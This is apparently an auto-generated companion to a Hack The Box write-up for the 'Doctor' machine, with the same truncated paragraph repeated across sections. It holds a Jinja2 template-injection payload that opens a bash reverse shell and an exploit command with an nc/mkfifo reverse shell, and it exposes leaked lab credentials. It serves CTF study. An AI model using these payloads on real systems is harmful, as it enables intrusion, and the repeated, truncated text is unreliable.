# DOCTOR | Kaosam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C2B4150899B5EB89`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Doctor/kaosam-Doctor.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Doctor/kaosam-Doctor.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Port scanning results: At port 80 we find a simple website: The first thing you can notice is the "doctors.htb" string on the page, so by adding the string to /etc/hosts you can navigate to http://doctors.htb Once this is done, a login screen appears: If we register and log in, we notice that the possibility of posting a new message appears on the platform. Once submitted, it will appear on the dashboard on the home page: If we analyze the source code we can see a commented HTML line: This leads to another section still in beta, containing an XML output: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injecti on Browsing on Github you can find a che

## Concept

Port scanning results: At port 80 we find a simple website: The first thing you can notice is the "doctors.htb" string on the page, so by adding the string to /etc/hosts you can navigate to http://doctors.htb Once this is done, a login screen appears: If we register and log in, we notice that the possibility of posting a new message appears on the platform. Once submitted, it will appear on the dashboard on the home page: If we analyze the source code we can see a commented HTML line: This leads to another section still in beta, containing an XML output: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injecti on Browsing on Github you can find a che

## Objective

Reproduce the documented solution for DOCTOR | Kaosam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- https://www.hackthebox.eu/home/users/profile/149676

## Tools

netcat, python

## Phases

### analysis: https://www.hackthebox.eu/home/users/profile/149676

Port scanning results: At port 80 we find a simple website: The first thing you can notice is the "doctors.htb" string on the page, so by adding the string to /etc/hosts you can navigate to http://doctors.htb Once this is done, a login screen appears: If we register and log in, we notice that the possibility of posting a new message appears on the platform. Once submitted, it will appear on the dashboard on the home page: If we analyze the source code we can see a commented HTML line: This leads

```bash
python3 exploit.py --host {target_ip} --username shaun --password
Guitar123 --lhost YOURIP --payload 'rm /tmp/f;mkfifo /tmp/f;cat
/tmp/f|/bin/sh -i 2>&1|nc YOURIP YOURPORT >/tmp/f'
```

**Expected:** {% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in
x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("bash -
c 'bash -i >& /dev/tcp/IPADDRESS/PORT 0>&1'").read()}}{%endif%}{%endfor%}
...
/var/log/apache2/backup:{target_ip} - - [05/Sep/2020:11:17:34 +2000] "POST
/reset_password?email=Guitar123" 500 453
"http://doctor.htb/reset_password"

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Doctor/kaosam-Doctor.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Doctor/kaosam-Doctor.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
